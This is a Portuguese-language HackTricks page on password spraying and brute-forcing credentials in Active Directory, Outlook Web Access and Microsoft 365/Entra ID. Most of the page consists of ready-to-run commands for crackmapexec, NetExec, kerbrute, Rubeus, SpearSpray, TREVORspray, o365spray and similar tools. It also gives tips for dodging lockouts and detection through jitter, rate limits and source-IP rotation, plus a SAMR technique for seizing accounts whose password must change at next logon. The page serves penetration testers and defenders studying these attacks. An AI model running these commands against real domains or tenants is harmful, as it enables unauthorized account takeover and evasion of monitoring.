# <span class="translation-source-anchor" id="password-spraying--brute-force"></span>Password Spraying / Força bruta

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="password-spraying"></span>**Ataque de força bruta por pulverização de senhas**

Depois de encontrar vários **nomes de usuário válidos** , você pode tentar as **senhas mais comuns** (leve em conta a política de senhas do ambiente) com cada um dos usuários descobertos.\
Por **padrão** , o **comprimento** **mínimo** da **senha** é **7**.

Listas de nomes de usuário comuns também podem ser úteis: [https://github.com/insidetrust/statistically-likely-usernames](https://github.com/insidetrust/statistically-likely-usernames)

Observe que você **pode bloquear algumas contas se tentar várias senhas incorretas** (por padrão, mais de 10).

### <span class="translation-source-anchor" id="get-password-policy"></span>Obter a política de senhas

Se você tiver credenciais de usuário ou um shell como usuário do domínio, poderá **obter a política de senhas com**:

```bash
# From Linux
crackmapexec <IP> -u 'user' -p 'password' --pass-pol

enum4linux -u 'username' -p 'password' -P <IP>

rpcclient -U "" -N 10.10.10.10;
rpcclient $>querydominfo

ldapsearch -h 10.10.10.10 -x -b "DC=DOMAIN_NAME,DC=LOCAL" -s sub "*" | grep -m 1 -B 10 pwdHistoryLength

# From Windows
net accounts

(Get-DomainPolicy)."SystemAccess" #From powerview
```

### <span class="translation-source-anchor" id="exploitation-from-linux-or-all"></span>Exploração a partir do Linux (ou de qualquer sistema)

- Usando **crackmapexec:**

```bash
crackmapexec smb <IP> -u users.txt -p passwords.txt
# Local Auth Spray (once you found some local admin pass or hash)
## --local-auth flag indicate to only try 1 time per machine
crackmapexec smb --local-auth 10.10.10.10/23 -u administrator -H 10298e182387f9cab376ecd08491764a0 | grep +
```

- Usando **NetExec (sucessor do CME)** para password spraying direcionado e com pouco ruído em SMB/WinRM:

```bash
# Optional: generate a hosts entry to ensure Kerberos FQDN resolution
netexec smb <DC_IP> --generate-hosts-file hosts && cat hosts /etc/hosts | sudo sponge /etc/hosts

# Spray a single candidate password against harvested users over SMB
netexec smb <DC_FQDN> -u users.txt -p 'Password123!' \
  --continue-on-success --no-bruteforce --shares

# Validate a hit over WinRM (or use SMB exec methods)
netexec winrm <DC_FQDN> -u <username> -p 'Password123!' -x "whoami"

# Tip: sync your clock before Kerberos-based auth to avoid skew issues
sudo ntpdate <DC_FQDN>
```

- Usando [**kerbrute**](https://github.com/ropnop/kerbrute) (Go)

```bash
# Password Spraying
./kerbrute_linux_amd64 passwordspray -d lab.ropnop.com [--dc 10.10.10.10] domain_users.txt Password123
# Brute-Force
./kerbrute_linux_amd64 bruteuser -d lab.ropnop.com [--dc 10.10.10.10] passwords.lst thoffman
```

- [**spray**](https://github.com/Greenwolf/Spray) _**(você pode indicar o número de tentativas para evitar bloqueios):**_<sup>[[3]](#references)</sup>

```bash
spray.sh -smb <targetIP> <usernameList> <passwordList> <AttemptsPerLockoutPeriod> <LockoutPeriodInMinutes> <DOMAIN>
```

- Usando [**kerbrute**](https://github.com/TarlogicSecurity/kerbrute) (Python) - NÃO RECOMENDADO, ÀS VEZES NÃO FUNCIONA<sup>[[2]](#references)</sup>

```bash
python kerbrute.py -domain jurassic.park -users users.txt -passwords passwords.txt -outputfile jurassic_passwords.txt
python kerbrute.py -domain jurassic.park -users users.txt -password Password123 -outputfile jurassic_passwords.txt
```

- Com o módulo `scanner/smb/smb_login` do **Metasploit**:

![Password Spraying - Força bruta: com o módulo scanner/smb/smb_login do Metasploit](<../../images/image (745).png>)

- Usando **rpcclient**:<sup>[[6]](#references)</sup>

```bash
# https://www.blackhillsinfosec.com/password-spraying-other-fun-with-rpcclient/
for u in $(cat users.txt); do
    rpcclient -U "$u%Welcome1" -c "getusername;quit" 10.10.10.10 | grep Authority;
done
```

#### <span class="translation-source-anchor" id="from-windows"></span>No Windows

- Com a versão do [Rubeus](https://github.com/Zer1t0/Rubeus) que inclui o módulo de força bruta:

```bash
# with a list of users
.\Rubeus.exe brute /users:<users_file> /passwords:<passwords_file> /domain:<domain_name> /outfile:<output_file>

# check passwords for all users in current domain
.\Rubeus.exe brute /passwords:<passwords_file> /outfile:<output_file>
```

- Com [**Invoke-DomainPasswordSpray**](https://github.com/dafthack/DomainPasswordSpray/blob/master/DomainPasswordSpray.ps1) (por padrão, ele pode gerar usuários a partir do domínio, obter a política de senhas do domínio e limitar as tentativas de acordo com ela):<sup>[[4]](#references)</sup>

```bash
Invoke-DomainPasswordSpray -UserList .\users.txt -Password 123456 -Verbose
```

- Com [**Invoke-SprayEmptyPassword.ps1**](https://github.com/S3cur3Th1sSh1t/Creds/blob/master/PowershellScripts/Invoke-SprayEmptyPassword.ps1)

```
Invoke-SprayEmptyPassword
```

### <span class="translation-source-anchor" id="identify-and-take-over-password-must-change-at-next-logon-accounts-samr"></span>Identificar e assumir o controle de contas com "A senha deve ser alterada no próximo logon" (SAMR)

Uma técnica de baixo ruído consiste em testar uma senha inofensiva/vazia e identificar as contas que retornam STATUS_PASSWORD_MUST_CHANGE, o que indica que a senha expirou à força e pode ser alterada sem conhecer a senha antiga.<sup>[[9]](#references)[[10]](#references)</sup>

Workflow:
- Enumerar usuários (força bruta de RID via SAMR) para montar a lista de alvos:

{{#ref}}
../../network-services-pentesting/pentesting-smb/rpcclient-enumeration.md
{{#endref}}

```bash
# NetExec (null/guest) + RID brute to harvest users
netexec smb <dc_fqdn> -u '' -p '' --rid-brute | awk -F'\\\\| ' '/SidTypeUser/ {print $3}' > users.txt
```

- Experimente uma senha vazia e continue após cada acerto para capturar contas que precisam ser alteradas no próximo logon:

```bash
# Will show valid, lockout, and STATUS_PASSWORD_MUST_CHANGE among results
netexec smb <DC.FQDN> -u users.txt -p '' --continue-on-success
```

- Para cada acerto, altere a senha via SAMR com o módulo do NetExec (não é necessária a senha antiga quando a opção «must change» está definida):

```bash
# Strong complexity to satisfy policy
env NEWPASS='P@ssw0rd!2025#' ; \
netexec smb <DC.FQDN> -u <User> -p '' -M change-password -o NEWPASS="$NEWPASS"

# Validate and retrieve domain password policy with the new creds
netexec smb <DC.FQDN> -u <User> -p "$NEWPASS" --pass-pol
```

Notas operacionais:
- Verifique se o relógio do host está sincronizado com o DC antes de operações baseadas em Kerberos: `sudo ntpdate <dc_fqdn>`.
- Um [+] sem (Pwn3d!) em alguns módulos (por exemplo, RDP/WinRM) significa que as credenciais são válidas, mas a conta não tem direitos de logon interativo.

## <span class="translation-source-anchor" id="brute-force"></span>Força bruta

```bash
legba kerberos --target 127.0.0.1 --username admin --password wordlists/passwords.txt --kerberos-realm example.org
```

### <span class="translation-source-anchor" id="kerberos-pre-auth-spraying-with-ldap-targeting-and-pso-aware-throttling-spearspray"></span>Ataques de password spraying com pré-autenticação Kerberos, direcionamento por LDAP e limitação de tentativas compatível com PSO (SpearSpray)

O password spraying baseado em pré-autenticação Kerberos reduz o ruído em comparação com tentativas de associação SMB/NTLM/LDAP e se alinha melhor às políticas de bloqueio do AD. O SpearSpray combina direcionamento baseado em LDAP, um mecanismo de padrões e reconhecimento de políticas (política do domínio + PSOs + margem para badPwdCount) para realizar o spraying com precisão e segurança. Também pode marcar principais comprometidos no Neo4j para análise de caminhos no BloodHound.<sup>[[1]](#references)</sup>

Ideias principais:
- Descoberta de usuários LDAP com paginação e suporte a LDAPS, opcionalmente usando filtros LDAP personalizados.
- Política de bloqueio do domínio e filtragem compatível com PSO para deixar uma margem configurável de tentativas (limite) e evitar bloquear usuários.
- Validação de pré-autenticação Kerberos usando bindings gssapi rápidos (gera eventos 4768/4771 nos DCs, em vez de 4625).
- Geração de senhas baseada em padrões, por usuário, usando variáveis como nomes e valores temporais derivados de pwdLastSet de cada usuário.
- Controle de vazão com threads, variação aleatória e número máximo de solicitações por segundo.
- Integração opcional com Neo4j para marcar usuários comprometidos no BloodHound.

Uso básico e descoberta:

```bash
# List available pattern variables
spearspray -l

# Basic run (LDAP bind over TCP/389)
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local

# LDAPS (TCP/636)
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local --ssl
```

Controle de direcionamento e padrões:

```bash
# Custom LDAP filter (e.g., target specific OU/attributes)
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local \
  -q "(&(objectCategory=person)(objectClass=user)(department=IT))"

# Use separators/suffixes and an org token consumed by patterns via {separator}/{suffix}/{extra}
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local -sep @-_ -suf !? -x ACME
```

Controles de furtividade e segurança:

```bash
# Control concurrency, add jitter, and cap request rate
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local -t 5 -j 3,5 --max-rps 10

# Leave N attempts in reserve before lockout (default threshold: 2)
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local -thr 2
```

Enriquecimento com Neo4j/BloodHound:

```bash
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local -nu neo4j -np bloodhound --uri bolt://localhost:7687
```

Visão geral do sistema de padrões (patterns.txt):

```text
# Example templates consuming per-user attributes and temporal context
{name}{separator}{year}{suffix}
{month_en}{separator}{short_year}{suffix}
{season_en}{separator}{year}{suffix}
{samaccountname}
{extra}{separator}{year}{suffix}
```

As variáveis disponíveis incluem:
- {name}, {samaccountname}
- Temporal a partir do pwdLastSet (ou de whenCreated) de cada usuário: {year}, {short_year}, {month_number}, {month_en}, {season_en}
- Auxiliares de composição e token da organização: {separator}, {suffix}, {extra}

Notas operacionais:
- Prefira consultar o emulador PDC com -dc para obter os dados mais confiáveis de badPwdCount e informações relacionadas à política.
- As redefinições de badPwdCount são acionadas na tentativa seguinte ao período de observação; use o limite e o tempo de espera para evitar problemas.
- As tentativas de pré-autenticação Kerberos aparecem como 4768/4771 na telemetria do DC; use variação aleatória e limitação de taxa para passar despercebido.

> Dica: o tamanho padrão de página LDAP do SpearSpray é 200; ajuste com -lps conforme necessário.

## <span class="translation-source-anchor" id="outlook-web-access"></span>Acesso Web do Outlook

Há várias ferramentas para **testar senhas em massa no Outlook**.

- Com [MSF Owa_login](https://www.rapid7.com/db/modules/auxiliary/scanner/http/owa_login/)
- com [MSF Owa_ews_login](https://www.rapid7.com/db/modules/auxiliary/scanner/http/owa_ews_login/)
- Com [Ruler](https://github.com/sensepost/ruler) (confiável!)<sup>[[5]](#references)</sup>
- Com [DomainPasswordSpray](https://github.com/dafthack/DomainPasswordSpray) (PowerShell)
- Com [MailSniper](https://github.com/dafthack/MailSniper) (PowerShell)

Para usar qualquer uma dessas ferramentas, você precisa de uma lista de usuários e de uma senha ou de uma pequena lista de senhas para testar.

```bash
./ruler-linux64 --domain reel2.htb -k brute --users users.txt --passwords passwords.txt --delay 0 --verbose
    [x] Failed: larsson:Summer2020
    [x] Failed: cube0x0:Summer2020
    [x] Failed: a.admin:Summer2020
    [x] Failed: c.cube:Summer2020
    [+] Success: s.svensson:Summer2020
```

## <span class="translation-source-anchor" id="microsoft-365--entra-id"></span>Microsoft 365 / ID do Microsoft Entra

Para testar senhas em serviços na nuvem, primeiro identifique se o tenant é **gerenciado**, **federado** ou **híbrido**, pois o endpoint e o comportamento de bloqueio podem diferir daqueles do AD local. No Microsoft Entra, o **Bloqueio Inteligente** altera a forma como as tentativas repetidas consomem o limite de bloqueio:<sup>[[7]](#references)</sup>

- Repetir a **mesma senha incorreta** não continua aumentando o contador de bloqueio, mas tentar **novas opções** aumenta.
- Os locais **familiares** e **não familiares** têm contadores **separados** .
- Os tenants que usam **autenticação de passagem (PTA)** não se beneficiam do rastreamento de hashes de senhas incorretas; portanto, trate-os mais como alvos sujeitos a bloqueios tradicionais.

Na prática, teste **uma senha por rodada**, mantenha um intervalo suficiente entre as rodadas e prefira ferramentas que possam descobrir o fluxo de autenticação real do tenant antes de enviar tentativas.

- Com [**TREVORspray**](https://github.com/blacklanternsecurity/TREVORspray), você pode fazer o reconhecimento do tenant, descobrir o `token_endpoint`, testar senhas em `msol`/`adfs`/`owa`/`okta` e alternar o tráfego entre vários IPs de saída:

```bash
# Enumerate tenant info, autodiscover, and the token endpoint
trevorspray --recon corp.com

# Spray against the discovered token endpoint with delay/jitter
trevorspray -u users.txt -p 'Winter2025!' \
  --url https://login.windows.net/<tenant-id>/oauth2/token \
  --delay 5 --jitter 3 --lockout-delay 60

# Round-robin between multiple SSH egress points
trevorspray -u users.txt -p 'Winter2025!' \
  --url https://login.windows.net/<tenant-id>/oauth2/token \
  --ssh root@1.2.3.4 root@4.3.2.1 --delay 5
```

- Com [**Spray365**](https://github.com/MarkoH17/Spray365), você pode pré-criar um **plano de execução** retomável, randomizar a ordem de autenticação e impor um **intervalo mínimo por usuário** para não ultrapassar o período de bloqueio:

```bash
# Generate a plan with shuffled auth order and a per-user minimum delay
python3 spray365.py generate normal -ep plan.s365 -d corp.com \
  -u users.txt -pf passwords.txt --delay 30 -mD 1800 \
  -S -rUA

# Execute the plan and abort after observing several lockouts
python3 spray365.py spray -ep plan.s365 -l 5
```

- Com o [**o365spray**](https://github.com/0xZDH/o365spray), você pode validar o locatário, enumerar usuários com módulos como `onedrive` e fazer password spraying via `oauth2` ou `adfs`, mantendo **uma tentativa por usuário** por janela de bloqueio. Se você já tiver uma API do FireProx, informe-a com `--proxy-url` para distribuir os IPs de origem:

```bash
o365spray --validate --domain corp.com
o365spray --enum -U users.txt --domain corp.com --enum-module onedrive
o365spray --spray -U valid.txt -P passwords.txt --count 1 --lockout 15 --domain corp.com
```

As táticas recentes dos operadores também passaram a adotar o **password spraying distribuído na nuvem**. O [**TeamFiltration**](https://github.com/Flangvik/TeamFiltration) oferece janelas de tempo, embaralhamento de senhas, password spraying em ADFS/M365 e exfiltração automática após a autenticação. Abusos recentes no mundo real também recorreram à enumeração de contas pela **API do Microsoft Teams** e à **rotação de regiões da AWS** para distribuir ondas de password spraying por várias regiões de origem.<sup>[[8]](#references)</sup>

## Google

- [https://github.com/ustayready/CredKing/blob/master/credking.py](https://github.com/ustayready/CredKing/blob/master/credking.py)

## Okta

- [https://github.com/ustayready/CredKing/blob/master/credking.py](https://github.com/ustayready/CredKing/blob/master/credking.py)
- [https://github.com/Rhynorater/Okta-Password-Sprayer](https://github.com/Rhynorater/Okta-Password-Sprayer)
- [https://github.com/knavesec/CredMaster](https://github.com/knavesec/CredMaster)

## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [SpearSpray – Aprimore o password spraying do Active Directory com inteligência sobre usuários](https://github.com/sikumy/spearspray)
- [2] [TarlogicSecurity/kerbrute – Força bruta de Kerberos com Impacket (Python)](https://github.com/TarlogicSecurity/kerbrute)
- [3] [Spray – Uma ferramenta de password spraying para credenciais do Active Directory](https://github.com/Greenwolf/Spray)
- [4] [Password spraying no Active Directory](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/active-directory-password-spraying)
- [5] [Password spraying no Outlook Web Access: shell remoto](https://www.ired.team/offensive-security/initial-access/password-spraying-outlook-web-access-remote-shell)
- [6] [Password spraying e outras atividades divertidas com RPCCLIENT](https://www.blackhillsinfosec.com/?p=5296)
- [7] [Bloqueio inteligente do Microsoft Entra](https://learn.microsoft.com/en-us/entra/identity/authentication/howto-password-smart-lockout)
- [8] [Proofpoint: invasores lançam o TeamFiltration: campanha de apropriação de contas](https://www.proofpoint.com/us/blog/threat-insight/attackers-unleash-teamfiltration-account-takeover-campaign)
- [9] [HTB Sendai – 0xdf: do password spraying ao gMSA e a DA/SYSTEM](https://0xdf.gitlab.io/2025/08/28/htb-sendai.html)
- [10] [HTB: Baby — LDAP anônimo → password spraying → SeBackupPrivilege → administrador do domínio](https://0xdf.gitlab.io/2025/09/19/htb-baby.html)

{{#include ../../banners/hacktricks-training.md}}
